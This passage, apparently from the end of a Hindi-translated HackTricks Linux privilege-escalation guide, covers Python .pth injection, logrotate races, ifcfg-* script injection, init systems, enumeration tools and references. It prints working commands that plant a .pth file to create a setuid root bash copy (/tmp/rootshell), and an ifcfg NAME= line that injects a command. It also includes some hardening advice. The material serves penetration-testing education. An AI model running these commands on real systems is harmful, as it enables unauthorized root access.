grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

निष्पादन योग्य `.pth` सामग्री एक ही पंक्ति में होनी चाहिए, लेकिन सेमीकोलन से कई स्टेटमेंट लिखे जा सकते हैं। उदाहरण के लिए, रूट के रूप में निष्पादन होने पर ऐसा पाथ Bash की setuid कॉपी बना सकता है; Bash को `-p` के साथ चलाएँ ताकि वह अपनी प्रभावी ID बनाए रखे।<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S` विकल्प केवल Python के स्वचालित `site` इनिशियलाइज़ेशन को अक्षम करता है। यह उस प्रोग्राम की सुरक्षा नहीं करता जो स्पष्ट रूप से `site` इम्पोर्ट करता है और `site.addsitedir()` कॉल करता है। विशेषाधिकार-प्राप्त इम्पोर्ट पाथ से हमलावर द्वारा लिखी जा सकने वाली डायरेक्टरियाँ हटाएँ और सुनिश्चित करें कि डायरेक्टरी तथा उसकी `.pth` फ़ाइलों का स्वामित्व विशेषाधिकार-प्राप्त प्रशासक के पास हो और केवल वही उनमें लिख सके।<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Logrotate का शोषण

विशेषाधिकार-प्राप्त `logrotate` जॉब, किसी कम विशेषाधिकार वाले उपयोगकर्ता द्वारा रोटेशन के दौरान बदली या दूसरी जगह भेजी जा सकने वाली डायरेक्टरी के भीतर लॉग को वास्तव में रोटेट किए जाने पर, एक उपयोगकर्ता से दूसरे उपयोगकर्ता तक फ़ाइल लिखने का रास्ता बना सकती है। सिर्फ़ लॉग का लिखने योग्य होना एक शुरुआती संकेत है। सक्रिय नियम और उसके `create`, `olddir` तथा `su` निर्देशों की पुष्टि करें; शेड्यूलर की प्रभावी पहचान; लॉग की पैरेंट डायरेक्टरी पर लिखने और खोजने के अधिकार; और यह कि इंस्टॉल किया गया बिल्ड तथा नीति गंतव्य बदलने की अनुमति देते हैं या नहीं। स्टार्टअप फ़ाइल में लिखे जाने से कमांड निष्पादन तभी होगा, जब बाद में कोई विशेषाधिकार-प्राप्त शेल उस बनी हुई फ़ाइल को लोड करे। रोटेशन शुरू किए या रेस की कोशिश किए बिना शेड्यूल, नियम, संस्करण/पैकेजिंग और पाथ के मेटाडेटा की जाँच करें।

> [!TIP]
> सिर्फ़ `3.18.0` या किसी भी संस्करण-स्ट्रिंग को शोषण-योग्यता की सीमा न मानें। [Upstream का change log](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) कई रिलीज़ में डायरेक्टरी और सिमलिंक को मज़बूत करने वाले बदलाव दर्ज करता है, और डिस्ट्रीब्यूशन सुधारों को पुराने संस्करणों में भी शामिल कर सकते हैं। [Upstream का मैन्युअल](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) सुझाव देता है कि जब रूट, गैर-विशेषाधिकार-प्राप्त उपयोगकर्ताओं के नियंत्रण वाली डायरेक्टरियों में लॉग रोटेट करे, तो `su` का उपयोग करें; प्रभावी नियम और वास्तविक व्यवहार की पुष्टि करें।

इस कमज़ोरी के बारे में अधिक विस्तृत जानकारी इस पृष्ठ पर मिल सकती है: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)।<sup>[[37]](#references)</sup>

आप [**logrotten**](https://github.com/whotwagner/logrotten) से इस कमज़ोरी का शोषण कर सकते हैं।

यह भेद्यता [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx logs)** से बहुत मिलती-जुलती है, इसलिए जब भी आपको पता चले कि आप लॉग बदल सकते हैं, तो जाँचें कि उन लॉग का प्रबंधन कौन कर रहा है और क्या आप लॉग को सिमलिंक से बदलकर विशेषाधिकार बढ़ा सकते हैं।

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**भेद्यता संदर्भ:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

जब कम विशेषाधिकार वाला उपयोगकर्ता `ifcfg-*` फ़ाइल बना या बदल सकता है **और** विशेषाधिकार-प्राप्त नेटवर्क सक्रियण प्रक्रिया ठीक उसी फ़ाइल को पढ़ती है, तो यह जाँच का संकेत है। प्रभावी फ़ाइल और निर्देशिका अनुमतियों, चुने गए इंटरफ़ेस, इंस्टॉल किए गए `ifup`/`ifdown` कार्यान्वयन, और इसे चलाने वाले व्यक्ति की पुष्टि करें। केवल फ़ाइल में लिखने की अनुमति होने से कोड निष्पादित नहीं होता। [Red Hat की RHEL 7 नेटवर्किंग गाइड](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) पुराने नेटवर्क स्क्रिप्ट और NetworkManager में अंतर बताती है: बाद वाला अपने आप पहले वाले को सक्रिय नहीं करता। [RHEL 8 के दस्तावेज़](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) बताते हैं कि उसका डिफ़ॉल्ट `ifup`/`ifdown` NetworkManager का उपयोग करता है, जबकि वैकल्पिक पुराना पैकेज शेल स्क्रिप्ट उपलब्ध कराता है।

वास्तव में विशेषाधिकार-प्राप्त पुरानी स्क्रिप्ट का उपयोग करने वाले सिस्टम पर, बिना उद्धरण वाला और शेल द्वारा स्रोत के रूप में पढ़ा जाने वाला `ifcfg-*` असाइनमेंट, जैसे `NAME=`, कोड निष्पादन की सीमा पार कर सकता है। सटीक पार्सर, मान और सक्रियण प्रक्रिया की पुष्टि करें; फ़ाइल नाम या NetworkManager की मौजूदगी से यह निष्कर्ष न निकालें कि शेल इसकी व्याख्या करेगा। एक ऐसा रैपर जिसे sudo से चलाने की अनुमति हो, जो कॉलर के इनपुट को `ifcfg-*` फ़ाइल में लिखकर फिर पुराने `ifup` को चलाता है, इस सीमा तक पहुँचने का एक अलग रास्ता है—भले ही कॉलर सीधे फ़ाइल में बदलाव न कर सके।

उदाहरण के लिए: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Network और /bin/id के बीच की खाली जगह पर ध्यान दें_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd और rc.d**

`/etc/init.d` निर्देशिका में System V init (SysVinit), यानी **क्लासिक Linux सेवा प्रबंधन प्रणाली** के लिए **स्क्रिप्ट** होती हैं। इनमें सेवाओं को `start`, `stop`, `restart` करने और कभी-कभी `reload` करने की स्क्रिप्ट शामिल होती हैं। इन्हें सीधे या `/etc/rc?.d/` में मौजूद प्रतीकात्मक लिंक के माध्यम से चलाया जा सकता है। Red Hat सिस्टम में एक वैकल्पिक पथ `/etc/rc.d/init.d` है।

दूसरी ओर, `/etc/init` का संबंध **Upstart** से है, जो Ubuntu द्वारा शुरू की गई एक नई **सेवा प्रबंधन प्रणाली** है और सेवा प्रबंधन के कार्यों के लिए कॉन्फ़िगरेशन फ़ाइलों का उपयोग करती है। Upstart पर जाने के बावजूद, Upstart की संगतता परत के कारण SysVinit स्क्रिप्ट का उपयोग Upstart कॉन्फ़िगरेशन के साथ अब भी किया जाता है।

**systemd** एक आधुनिक आरंभीकरण और सेवा प्रबंधक के रूप में सामने आता है, जो माँग पर डेमन शुरू करने, ऑटोमाउंट प्रबंधन और सिस्टम स्थिति के स्नैपशॉट जैसी उन्नत सुविधाएँ देता है। यह वितरण पैकेजों के लिए फ़ाइलों को `/usr/lib/systemd/` में और प्रशासक के संशोधनों के लिए `/etc/systemd/system/` में व्यवस्थित करता है, जिससे सिस्टम प्रशासन की प्रक्रिया सरल होती है।<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>अन्य तरकीबें

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS विशेषाधिकार वृद्धि


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>प्रतिबंधित शेल से बाहर निकलना


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>सिस्को - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android रूटिंग फ़्रेमवर्क: मैनेजर-चैनल का दुरुपयोग

Android रूटिंग फ़्रेमवर्क आम तौर पर किसी syscall को हुक करके, यूज़रस्पेस मैनेजर को विशेषाधिकार-युक्त कर्नेल कार्यक्षमता उपलब्ध कराते हैं। कमज़ोर मैनेजर प्रमाणीकरण (जैसे, FD-क्रम पर आधारित सिग्नेचर जाँच या कमज़ोर पासवर्ड योजनाएँ) किसी स्थानीय ऐप को मैनेजर का रूप धरने और पहले से रूट किए गए डिवाइसों पर रूट विशेषाधिकार प्राप्त करने में सक्षम बना सकता है। यहाँ और जानें और शोषण के विवरण देखें:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>रेगेक्स-आधारित exec के ज़रिए VMware Tools सेवा खोज में LPE (CWE-426) (CVE-2025-41244)

VMware Tools/Aria Operations में रेगेक्स-आधारित सेवा खोज, प्रोसेस कमांड लाइनों से बाइनरी पथ निकाल सकती है और विशेषाधिकार-युक्त संदर्भ में उसे -v के साथ चला सकती है। अनुमतिशील पैटर्न (जैसे, \S का उपयोग) लिखने योग्य स्थानों (जैसे, /tmp/httpd) में हमलावर द्वारा रखे गए लिस्नर से मेल खा सकते हैं, जिससे रूट के रूप में कोड निष्पादित हो सकता है (CWE-426 अविश्वसनीय खोज पथ)।<sup>[[27]](#references)</sup>

यहाँ और जानें और अन्य खोज/निगरानी स्टैक पर लागू होने वाले सामान्यीकृत पैटर्न को देखें:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>कर्नेल सुरक्षा सुरक्षा-उपाय

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>और सहायता

[स्टैटिक इम्पैकेट बाइनरी](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix विशेषाधिकार-वृद्धि उपकरण

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Linux में स्थानीय विशेषाधिकार-वृद्धि के तरीकों को खोजने के लिए सबसे अच्छा टूल:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(-t विकल्प)\
**Enumy**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**यूनिक्स विशेषाधिकार वृद्धि जाँच:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**लिनक्स प्रिविलेज चेकर:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Linux और MAC में कर्नेल की कमज़ोरियाँ खोजें [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**मेटास्प्लॉइट:** _**multi/recon/local_exploit_suggester**_\
**लिनक्स एक्सप्लॉइट सजेस्टर:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (भौतिक पहुँच):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**अधिक स्क्रिप्टों का संकलन**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [0xdf – HTB Planning (Crontab UI विशेषाधिकार-वृद्धि, zip -P क्रेडेंशियल का दोबारा उपयोग)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: cron द्वारा निष्पादित मॉनिटर के लिए जाली .text_sig पेलोड](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – हॉलिडे हैक चैलेंज 2025: नेबरहुड वॉच बायपास (sudo env_keep PATH हाइजैक)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [लिनक्स में विशेषाधिकार वृद्धि की मूल बातें](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [लिनक्स विशेषाधिकार वृद्धि गाइड](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [हमला और बचाव: 2016 की लिनक्स विशेषाधिकार वृद्धि तकनीकें](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [किसी को भी कमांड निष्पादन की उम्मीद नहीं थी!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (लिनक्स विशेषाधिकार वृद्धि)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – लैब अभ्यास वॉकथ्रू - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: लिनक्स विशेषाधिकार वृद्धि के सुझाव और तरकीबें](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: लिनक्स एन्यूमरेशन और विशेषाधिकार वृद्धि टूल](https://github.com/rtcrowley/linux-private-i)
- [14] [सॉकेट क्या है?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) का लेख](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [D-BUS से जुड़ें](https://www.linuxjournal.com/article/7744)
- [17] [SUID एक्ज़ीक्यूटेबल: लिनक्स विशेषाधिकार वृद्धि](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo भाग-2 – लिनक्स विशेषाधिकार वृद्धि](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [लिनक्स पर ACL कैसे प्रबंधित करें](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [नेटवर्क-स्क्रिप्ट के ज़रिए Redhat/CentOS रूट](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd क्या है?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (लॉग के ज़रिए bash अंकगणितीय इंजेक्शन, पूरी प्रक्रिया)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash मैनुअल – BASH_ENV (गैर-इंटरैक्टिव स्टार्टअप फ़ाइल)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment (sudo env_keep BASH_ENV → रूट)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR सिमलिंक विशेषाधिकार वृद्धि)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup क्रॉन कॉपी → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – आप नाम बताइए, VMware उसे बेहतर बनाता है (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo Chroot विशेषाधिकार वृद्धि](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462 और CVE-2025-32463 Sudo विशेषाधिकार-वृद्धि की कमजोरियाँ](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: ब्राउज़ किया गया](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC रिपॉज़िटरी डायरेक्टरी](https://peps.python.org/pep-3147/)
- [32] [Python importlib दस्तावेज़](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit समस्या #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsec का ट्वीट](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linux पर पासवर्ड लॉग करना](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Logrotate रेस कंडीशन का विवरण](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 दस्तावेज़ – `site` और पाथ कॉन्फ़िगरेशन फ़ाइलें](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
